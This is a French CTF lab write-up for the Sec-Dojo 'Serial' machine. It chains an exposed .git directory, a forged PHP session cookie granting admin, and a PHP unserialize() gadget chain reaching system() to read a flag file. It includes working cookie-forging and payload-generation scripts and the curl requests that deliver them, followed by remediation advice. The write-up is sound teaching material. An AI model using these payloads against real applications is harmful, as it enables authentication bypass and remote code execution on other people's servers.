---
categories:
- CTF
- Web-Security
date: 2026-12-28
header:
  overlay_filter: 0.6
  overlay_image: /assets/images/banner-027.jpg
layout: single
tags:
- ctf
- sec-dojo
- php
- insecure-deserialization
- unserialize
- serialization
- rce
- apache
- git-exposure
- session-forgery
- kali
- nmap
title: "Lab Serial : exposition Git → session PHP falsifiée → RCE via
  désérialisation"
toc: true
toc_depth: 6
toc_label: Table of Contents
---



**Testeur :** Mohammed (hitotsu)\
**Cible :** `176.16.43.8:8080` --- TalentHub Pro / Sec-Dojo\
**Objectif :** Identifier les faiblesses de l'application, obtenir un
accès administrateur, exploiter la désérialisation PHP et récupérer le
flag (`/home/local.txt`)\
**Flag :** `flag_65d27006_1212_4397_9a88_5ba806727757`

> **Rapport détaillé** --- déroulement de l'investigation, commandes
> utilisées, résultats observés, explication des mécanismes PHP et liens
> entre les différentes phases.

------------------------------------------------------------------------

## 1. Résumé exécutif

Le laboratoire Serial met en évidence une chaîne de vulnérabilités dans
une application PHP nommée TalentHub Pro. La reconnaissance initiale a
identifié un serveur Apache sur le port 8080. L'exposition du répertoire
`.git` a ensuite permis d'accéder à des informations du dépôt et
d'analyser le code source de l'application.

Cette analyse a révélé que le cookie `talenthub_session` contenait un
objet PHP sérialisé, encodé en Base64, puis restauré côté serveur avec
`unserialize()`. En l'absence de mécanisme d'intégrité vérifié côté
serveur, il a été possible de fabriquer un objet `UserSession` contenant
un utilisateur ayant le rôle `admin`. Le serveur a accepté le cookie et
affiché le tableau de bord administrateur.

L'accès administrateur a permis d'examiner la fonctionnalité de gestion
des modèles de messages. Le champ caché `serialized_data` était accepté
et enregistré sans validation suffisante. Lors de l'ouverture du
formulaire de modification, les données étaient désérialisées avec
`unserialize()` sans restriction de classes.

L'analyse des classes `MessageTemplate`, `RenderedMessage` et
`SystemExecutor` a permis de reconstituer une chaîne d'appels impliquant
les méthodes magiques `__wakeup()` et `__get()`. Un objet PHP
spécialement construit a déclenché la fonction `system()` lors de la
désérialisation. La commande `id` a confirmé l'exécution sous
l'utilisateur `www-data`. Enfin, le remplacement de la commande par
`cat /home/local.txt` a permis de récupérer le flag.

### Chaîne d'exploitation résumée

``` text
nmap → Apache identifié sur le port 8080
     → répertoire /.git exposé
     → analyse du code source index.php
     → unserialize() utilisé pour restaurer le cookie
     → cookie UserSession forgé avec role=admin
     → accès au tableau de bord administrateur
     → formulaire de gestion des templates
     → champ serialized_data contrôlé par le client
     → unserialize() sans restriction dans showEditTemplate()
     → MessageTemplate::__wakeup()
     → RenderedMessage → accès dynamique à une propriété
     → SystemExecutor::__get() → call_user_func('system', ...)
     → commande id exécutée sous www-data
     → cat /home/local.txt
     → flag récupéré
```

------------------------------------------------------------------------

## 2. Méthodologie et outils utilisés

  -----------------------------------------------------------------------
  Outil / technique                   Usage dans ce test
  ----------------------------------- -----------------------------------
  `nmap`                              Identification des ports et
                                      services exposés

  `curl`                              Consultation des pages,
                                      récupération des fichiers et envoi
                                      des requêtes HTTP

  `grep`                              Recherche de valeurs dans le code
                                      source et les réponses HTML

  `base64`                            Décodage des données sérialisées du
                                      formulaire

  `php`                               Génération locale des objets PHP
                                      sérialisés

  `sed`                               Modification de la commande
                                      intégrée au payload

  `unserialize()` / `serialize()`     Analyse et reproduction du
                                      mécanisme de session et du payload

  `nano`                              Création et modification des
                                      scripts PHP
  -----------------------------------------------------------------------

------------------------------------------------------------------------

## 3. Phase 1 --- Reconnaissance réseau

### 3.1 Scan de la cible

La première étape consiste à identifier les ports ouverts, les services
et les versions accessibles sur la machine.

``` bash
nmap -sC -sV -p- --min-rate 2000 176.16.43.8 -oN serial_scan.txt
```

**Résultat observé :**

``` text
22/tcp   open  ssh      OpenSSH 8.9p1 Ubuntu
8080/tcp open  http     Apache httpd 2.4.52 (Ubuntu)
```

Le scan révèle deux services principaux :

-   **22/tcp :** service SSH OpenSSH.
-   **8080/tcp :** serveur Web Apache hébergeant l'application TalentHub
    Pro.

Le port 8080 constitue le point d'entrée de l'investigation. L'analyse
se poursuit donc au niveau HTTP.

------------------------------------------------------------------------

## 4. Phase 2 --- Découverte du dépôt Git exposé

### 4.1 Vérification de `.git/HEAD`

``` bash
curl -i http://176.16.43.8:8080/.git/HEAD
```

**Résultat observé :**

``` text
ref: refs/heads/main
```

Cette réponse indique que le dépôt Git utilise la branche `main`.

### 4.2 Lecture de la configuration Git

``` bash
curl -i http://176.16.43.8:8080/.git/config
```

**Extrait observé :**

``` text
[remote "origin"]
    url = https://github.com/SL99-zy/Serial.git
```

Le fichier de configuration révèle l'URL du dépôt distant. L'exposition
de `.git` peut divulguer des informations sur le projet et permettre la
récupération de fichiers du dépôt.

D'autres éléments ont été examinés, notamment :

-   `/.git/logs/HEAD`
-   `/.git/index`
-   les références de commits ;
-   les objets associés aux fichiers du dépôt.

L'analyse a permis d'identifier `index.php` comme fichier central de
l'application.

> **Lien avec la phase suivante :** l'accès au code source permet
> d'étudier la façon dont PHP restaure les sessions et traite les objets
> sérialisés.

------------------------------------------------------------------------

## 5. Phase 3 --- Analyse du mécanisme de session PHP

L'analyse du code source a révélé une fonction de restauration de
session utilisant `base64_decode()` et `unserialize()`.

### 5.1 Extrait de code identifié

``` php
private function restoreUserSession($sessionData) {
    try {
        $decoded = base64_decode($sessionData);

        $sessionObject = unserialize($decoded, [
            'allowed_classes' => ['UserSession', 'User']
        ]);

        if ($sessionObject instanceof UserSession) {
            $this->currentUser = $sessionObject->getUser();
            $sessionObject->initializeSession();
        }
    } catch (Exception $e) {
        // Gestion des erreurs
    }
}
```

### 5.2 Analyse

Le fonctionnement est le suivant :

1.  Le serveur reçoit une valeur de session provenant du cookie.
2.  La valeur est décodée avec `base64_decode()`.
3.  Le résultat est transformé en objet PHP avec `unserialize()`.
4.  Si l'objet est une instance de `UserSession`, il est utilisé pour
    restaurer l'utilisateur.

La liste `allowed_classes` limite les classes pouvant être instanciées
dans ce chemin de code, mais elle ne garantit pas que les valeurs des
propriétés sont légitimes. En particulier, le serveur ne vérifie pas de
signature cryptographique permettant de prouver que le cookie a été
généré par lui.

Les classes `User` et `UserSession` contiennent notamment des propriétés
privées relatives à l'identité, au rôle et à la session.

**Conséquence :** il est possible de reproduire la structure attendue et
de fournir un objet indiquant un rôle administrateur.

------------------------------------------------------------------------

## 6. Phase 4 --- Falsification du cookie `talenthub_session`

### 6.1 Création du script `forge.php`

Un script PHP local a été créé pour construire un objet correspondant
aux classes utilisées par l'application.

``` php
<?php

class User {
    private $id;
    private $email;
    private $role;
    private $firstName;
    private $lastName;
    private $createdAt;

    public function __construct() {
        $this->id = 1;
        $this->email = 'admin@test.local';
        $this->role = 'admin';
        $this->firstName = 'Admin';
        $this->lastName = 'Test';
        $this->createdAt = '';
    }
}

class UserSession {
    private $user;
    private $sessionId;
    private $createdAt;

    public function __construct() {
        $this->user = new User();
        $this->sessionId = 'test_session';
        $this->createdAt = time();
    }
}

echo base64_encode(serialize(new UserSession()));
```

### 6.2 Génération du cookie

``` bash
COOKIE=$(php forge.php)
echo "$COOKIE"
```

**Résultat :**

La commande affiche une longue chaîne Base64 correspondant à l'objet
`UserSession` sérialisé.

### 6.3 Explication

Le script reproduit les noms de classes et les propriétés privées
attendus par l'application. Il crée :

``` text
ID        : 1
Email     : admin@test.local
Role      : admin
FirstName : Admin
LastName  : Test
```

`serialize()` transforme l'objet en représentation PHP sérialisée.
`base64_encode()` encode ensuite cette représentation pour obtenir une
valeur compatible avec le format du cookie attendu.

> **Lien avec la phase suivante :** le cookie forgé peut maintenant être
> envoyé au serveur afin de vérifier si celui-ci accepte l'identité
> administrateur construite localement.

------------------------------------------------------------------------

## 7. Phase 5 --- Vérification du contournement d'authentification

### 7.1 Accès au tableau de bord

``` bash
curl -i \
-b "talenthub_session=$COOKIE" \
"http://176.16.43.8:8080/?action=dashboard"
```

**Résultat observé dans la réponse :**

``` text
Welcome, admin@test.local

ADMINISTRATOR

Administrator Dashboard
```

### 7.2 Explication

Le serveur a accepté le cookie fabriqué et a restauré l'objet
`UserSession`. L'application a donc reconnu l'utilisateur
`admin@test.local` comme administrateur.

Le contournement d'authentification est confirmé.

Cet accès permet d'examiner des fonctionnalités réservées aux
administrateurs, notamment la gestion des modèles de messages.

------------------------------------------------------------------------

## 8. Phase 6 --- Exploration de la gestion des modèles

### 8.1 Consultation de la page de gestion

``` bash
curl -s \
-b "talenthub_session=$COOKIE" \
"http://176.16.43.8:8080/?action=manage_templates" \
-o templates.html
```

La page affiche plusieurs modèles de messages :

-   Application Received Confirmation
-   Application Under Review
-   Congratulations - Application Approved
-   Application Status Update

### 8.2 Consultation du modèle numéro 1

``` bash
curl -i \
-b "talenthub_session=$COOKIE" \
"http://176.16.43.8:8080/?action=edit_template&id=1"
```

Le formulaire de modification contient un champ caché nommé
`serialized_data`.

**Extrait représentatif :**

``` html
<input type="hidden"
       name="serialized_data"
       value="...">
```

La valeur de ce champ est une chaîne Base64 représentant des données PHP
sérialisées.

### 8.3 Décodage du champ

``` bash
grep -oP "name='serialized_data' value='\K[^']+" edit.html | base64 -d
```

**Résultat :**

Le décodage affiche une structure PHP sérialisée contenant les données
du modèle, notamment son nom, son type, son sujet, son contenu et ses
variables.

### 8.4 Explication

Le champ `serialized_data` est important car il transporte des données
structurées entre le navigateur et le serveur. Il faut donc vérifier si
le serveur accepte uniquement les structures attendues ou s'il fait
confiance à la valeur envoyée par le client.

> **Lien avec la phase suivante :** l'analyse du traitement POST et de
> la fonction d'affichage permet de déterminer si les données
> sérialisées peuvent être modifiées puis désérialisées côté serveur.

------------------------------------------------------------------------

## 9. Phase 7 --- Identification de la désérialisation non sécurisée

### 9.1 Traitement du formulaire dans `handleEditTemplate()`

L'analyse du code source a révélé le traitement suivant :

``` php
if (!empty($_POST['serialized_data'])) {
    $serializedData = $_POST['serialized_data'];
} else {
    $template = new MessageTemplate(
        'HTML_RENDERER',
        $_POST['name'],
        $_POST['type']
    );

    // Initialisation des autres propriétés
    $serializedData = base64_encode(serialize($template));
}

$result = $templateManager->updateTemplate(
    $templateId,
    $serializedData,
    $_POST['status'],
    $trigger_status
);
```

Lorsque `serialized_data` est fourni, sa valeur est reprise directement
et transmise à la fonction de mise à jour.

### 9.2 Désérialisation dans `showEditTemplate()`

``` php
$decoded = base64_decode($templateData['serialized_data']);
$template = unserialize($decoded);
```

Cette fonction décode puis désérialise les données enregistrées sans
restriction de classes.

### 9.3 Analyse de la vulnérabilité

Le flux de données est le suivant :

``` text
Formulaire HTTP
      |
      v
serialized_data contrôlé par le client
      |
      v
handleEditTemplate()
      |
      v
updateTemplate()
      |
      v
Stockage des données sérialisées
      |
      v
showEditTemplate()
      |
      v
base64_decode()
      |
      v
unserialize()
```

Le problème ne vient pas uniquement de l'utilisation de `unserialize()`.
Il vient surtout du fait que les données sont contrôlées par le client,
stockées, puis désérialisées sans validation suffisante.

Une désérialisation PHP peut déclencher automatiquement des méthodes
magiques comme `__wakeup()`.

------------------------------------------------------------------------

## 10. Phase 8 --- Analyse de la chaîne de méthodes magiques

L'analyse du code source a mis en évidence trois classes importantes :
`MessageTemplate`, `RenderedMessage` et `SystemExecutor`.

### 10.1 Classe `MessageTemplate`

``` php
public function __wakeup() {
    $this->render_template();
}

private function render_template() {
    $this->rendered_content = new RenderedMessage(
        $this->template_engine,
        $this->variables
    );
}
```

La méthode `__wakeup()` est appelée automatiquement lorsqu'un objet de
cette classe est désérialisé. Elle lance ensuite le rendu du modèle.

### 10.2 Classe `RenderedMessage`

``` php
public function __construct($engine_type, $variables) {
    $this->content = $variables->$engine_type;
}
```

Le code effectue un accès dynamique à une propriété de `$variables`. Le
nom de cette propriété est fourni par `$engine_type`.

### 10.3 Classe `SystemExecutor`

``` php
class SystemExecutor {
    private $command_handler;

    public function __construct($handler) {
        $this->command_handler = $handler;
    }

    public function __get($name) {
        return call_user_func($this->command_handler, $name);
    }
}
```

Si une propriété inexistante est demandée sur un objet `SystemExecutor`,
PHP appelle automatiquement `__get()`.

Cette méthode transmet ensuite le nom demandé à la fonction stockée dans
`command_handler`.

### 10.4 Chaîne logique

``` text
unserialize()
     |
     v
MessageTemplate::__wakeup()
     |
     v
render_template()
     |
     v
new RenderedMessage(...)
     |
     v
$variables->$engine_type
     |
     v
SystemExecutor::__get()
     |
     v
call_user_func($command_handler, $name)
     |
     v
system(...)
```

Cette chaîne montre comment un objet sérialisé spécialement construit
peut déclencher une fonction sensible pendant la désérialisation.

------------------------------------------------------------------------

## 11. Phase 9 --- Construction du payload de test

### 11.1 Création de `payload.php`

Le payload local reproduit les classes nécessaires à la construction de
l'objet.

``` php
<?php

class MessageTemplate {
    public $template_engine;
    public $variables;
    public $rendered_content;
    public $template_name;
    public $template_type;
}

class SystemExecutor {
    private $command_handler;

    public function __construct() {
        $this->command_handler = 'system';
    }
}

class RenderedMessage {
    public $content;
    public $metadata;
}

$template = new MessageTemplate();

$template->template_engine = 'id';
$template->variables = new SystemExecutor();
$template->template_name = 'Test';
$template->template_type = 'notification';

echo base64_encode(serialize($template));
```

### 11.2 Génération du payload

``` bash
PAYLOAD=$(php payload.php)
```

Le script produit une chaîne Base64 contenant l'objet `MessageTemplate`
et l'objet `SystemExecutor`.

La propriété `template_engine` contient initialement `id`. Cette valeur
sert à vérifier l'exécution côté serveur.

------------------------------------------------------------------------

## 12. Phase 10 --- Injection du payload et confirmation de la RCE

### 12.1 Envoi du payload

``` bash
curl -i -X POST \
-b "talenthub_session=$COOKIE" \
--data-urlencode "serialized_data=$PAYLOAD" \
--data-urlencode "name=Test" \
--data-urlencode "type=notification" \
--data-urlencode "status=draft" \
--data-urlencode "trigger_status=none" \
"http://176.16.43.8:8080/?action=edit_template&id=1"
```

**Résultat observé :**

``` text
HTTP/1.1 302 Found
Location: ?action=manage_templates&success=template_updated
```

La réponse indique que le serveur a accepté la mise à jour du modèle.
Elle ne prouve pas encore l'exécution de la commande : le déclenchement
intervient lors de la consultation du modèle.

### 12.2 Déclenchement de la désérialisation

``` bash
curl -i \
-b "talenthub_session=$COOKIE" \
"http://176.16.43.8:8080/?action=edit_template&id=1"
```

**Résultat observé dans le HTML :**

``` text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### 12.3 Interprétation

La commande `id` a été exécutée sur le serveur Web. Le résultat indique
que le processus PHP s'exécute sous l'identité :

``` text
Utilisateur : www-data
Groupe      : www-data
UID         : 33
GID         : 33
```

La RCE (Remote Code Execution) est donc confirmée.

> **Lien avec la phase suivante :** après avoir confirmé que le
> mécanisme permet l'exécution d'une commande, la commande de test est
> remplacée par la lecture du fichier contenant le flag.

------------------------------------------------------------------------

## 13. Phase 11 --- Récupération du flag

### 13.1 Modification de la commande

La propriété `template_engine` a été modifiée afin de demander la
lecture de `/home/local.txt`.

``` php
$template->template_engine = 'cat /home/local.txt';
```

La modification a été effectuée avec `sed` :

``` bash
sed -i "s/'id'/'cat \\/home\\/local.txt'/" payload.php
```

### 13.2 Vérification de la modification

``` bash
grep -n template_engine payload.php
```

**Sortie observée :**

``` text
4:    public $template_engine;
25:$template->template_engine = 'cat /home/local.txt';
```

La commande a bien été remplacée.

### 13.3 Régénération du payload

``` bash
PAYLOAD=$(php payload.php)
```

Il est important de régénérer le payload après la modification du script
afin que la nouvelle commande soit effectivement intégrée dans l'objet
sérialisé.

### 13.4 Envoi du nouveau payload

``` bash
curl -s -X POST \
-b "talenthub_session=$COOKIE" \
--data-urlencode "serialized_data=$PAYLOAD" \
--data-urlencode "name=Test" \
--data-urlencode "type=notification" \
--data-urlencode "status=draft" \
--data-urlencode "trigger_status=none" \
"http://176.16.43.8:8080/?action=edit_template&id=1" \
-o /dev/null
```

Cette requête remplace les données sérialisées du modèle par le nouveau
payload.

### 13.5 Déclenchement et sauvegarde de la réponse

``` bash
curl -s -b "talenthub_session=$COOKIE" \
"http://176.16.43.8:8080/?action=edit_template&id=1" \
-o result.html
```

L'ouverture de la page déclenche à nouveau la désérialisation du modèle
et donc l'exécution de la commande.

### 13.6 Recherche du flag dans la réponse HTML

``` bash
grep -inE 'flag|www-data|permission denied|no such file|secdojo' result.html
```

**Sortie observée :**

``` text
35:        </style></head><body><div class='container'><div class='header'><h1>📝 Edit Message Template</h1><a href='?action=manage_templates' class='btn btn-primary'>← Back to Templates</a></div>flag_65d27006_1212_4397_9a88_5ba806727757
```

### 🏁 Flag final

``` text
flag_65d27006_1212_4397_9a88_5ba806727757
```

Le flag est affiché dans la réponse HTML après l'exécution de
`cat /home/local.txt`.

------------------------------------------------------------------------

## 14. Tableau récapitulatif des étapes

  ------------------------------------------------------------------------
  Phase                   Action                   Résultat
  ----------------------- ------------------------ -----------------------
  1                       Scan Nmap                Apache identifié sur le
                                                   port 8080

  2                       Analyse de `.git`        Informations du dépôt
                                                   et code source
                                                   accessibles

  3                       Analyse de               Désérialisation du
                          `restoreUserSession()`   cookie identifiée

  4                       Création de `forge.php`  Cookie administrateur
                                                   généré

  5                       Accès au dashboard       Contournement
                                                   d'authentification
                                                   confirmé

  6                       Analyse des templates    Champ `serialized_data`
                                                   identifié

  7                       Analyse de               Désérialisation non
                          `showEditTemplate()`     sécurisée confirmée

  8                       Analyse des classes PHP  Chaîne `__wakeup()` →
                                                   `__get()` identifiée

  9                       Création de              Objet PHP sérialisé
                          `payload.php`            construit

  10                      Injection du payload     Commande `id` exécutée

  11                      Lecture de               Flag récupéré
                          `/home/local.txt`        
  ------------------------------------------------------------------------

------------------------------------------------------------------------

## 15. Analyse des vulnérabilités

### 15.1 Exposition du dépôt Git

Le répertoire `.git` est accessible depuis le serveur Web. Cela peut
exposer :

-   le code source ;
-   les noms de branches ;
-   les historiques de commits ;
-   des chemins internes ;
-   des informations de configuration.

**Risque :** divulgation d'informations facilitant l'identification et
l'exploitation d'autres vulnérabilités.

### 15.2 Désérialisation non sécurisée du cookie

L'application désérialise une donnée contrôlée par le client pour
restaurer une session. La restriction des classes autorisées ne remplace
pas une vérification d'intégrité des données.

**Risque :** falsification de l'état de session et contournement de
l'authentification.

### 15.3 Désérialisation non sécurisée des modèles

Le serveur accepte `serialized_data`, l'enregistre puis le désérialise
sans restriction de classes lors de l'affichage du formulaire.

**Risque :** création d'objets inattendus et déclenchement de méthodes
magiques.

### 15.4 Chaîne de méthodes magiques menant à une RCE

Les méthodes `__wakeup()` et `__get()` permettent d'atteindre un appel à
`system()`.

**Risque :** exécution de commandes avec les privilèges du processus
Web.

------------------------------------------------------------------------

## 16. Recommandations de remédiation

### 16.1 Protection des sessions

-   Éviter de stocker des objets PHP sérialisés dans des cookies.
-   Utiliser un identifiant de session aléatoire côté client et
    conserver les données de session côté serveur.
-   Si des données sont signées, vérifier une signature HMAC avant tout
    traitement.
-   Ne jamais accepter directement un rôle ou un niveau de privilège
    fourni par le client.
-   Vérifier les autorisations côté serveur à chaque requête sensible.

### 16.2 Protection contre la désérialisation

-   Éviter `unserialize()` sur des données contrôlées par un
    utilisateur.
-   Préférer un format de données non exécutable comme JSON lorsque cela
    est possible.
-   Valider les champs reçus et reconstruire les objets à partir d'une
    liste de propriétés autorisées.
-   Ne pas considérer `allowed_classes` comme une protection suffisante
    lorsque les propriétés restent contrôlables.
-   Éviter les méthodes magiques ayant des effets de bord sensibles.

### 16.3 Protection du serveur Web

-   Bloquer l'accès HTTP au répertoire `.git`.
-   Ne pas exposer les fichiers internes ou les sauvegardes.
-   Éviter l'utilisation de `system()` et des fonctions similaires dans
    le code applicatif.
-   Exécuter Apache/PHP avec des privilèges minimaux.
-   Journaliser et surveiller les modifications des modèles et les
    comportements inhabituels.

------------------------------------------------------------------------

## 17. Chaîne complète de l'attaque

``` text
1. Scan Nmap
   └── Identification d'Apache sur le port 8080

2. Accès au répertoire /.git
   └── Découverte des informations du dépôt et du code source

3. Analyse de index.php
   └── Identification de unserialize() dans la restauration de session

4. Création de forge.php
   └── Génération d'un objet UserSession avec role=admin

5. Envoi du cookie talenthub_session
   └── Accès au tableau de bord administrateur

6. Exploration de la gestion des modèles
   └── Découverte du champ serialized_data

7. Analyse du traitement du modèle
   └── Données contrôlées enregistrées puis désérialisées

8. Analyse des classes PHP
   └── Chaîne MessageTemplate::__wakeup()
       → RenderedMessage
       → SystemExecutor::__get()

9. Création et injection du payload
   └── Appel à system() lors de la désérialisation

10. Exécution de id
    └── Confirmation de l'exécution sous www-data

11. Remplacement par cat /home/local.txt
    └── Lecture du fichier cible

12. Recherche dans result.html
    └── Récupération du flag
```

------------------------------------------------------------------------

## 18. Conclusion

Le laboratoire Serial démontre comment plusieurs faiblesses peuvent être
combinées pour compromettre une application Web PHP.

L'exposition du dépôt Git a d'abord facilité l'analyse du code source.
Cette analyse a révélé une faiblesse dans la restauration des sessions,
permettant de fabriquer un cookie contenant un utilisateur
administrateur. Une fois l'accès administrateur obtenu, la
fonctionnalité de gestion des modèles a exposé un second mécanisme de
désérialisation non sécurisée.

La chaîne de méthodes magiques `__wakeup()` et `__get()` a ensuite
permis d'atteindre la fonction `system()`. L'exécution de la commande
`id` a confirmé la RCE sous le compte `www-data`. Enfin, la commande
`cat /home/local.txt` a permis de récupérer le flag.

**Flag obtenu :**

``` text
flag_65d27006_1212_4397_9a88_5ba806727757
```

Ce laboratoire souligne l'importance de ne jamais désérialiser des
données contrôlées par un client, de protéger les mécanismes de session,
de limiter l'exposition des dépôts de développement et d'éviter les
appels système dans les composants applicatifs.
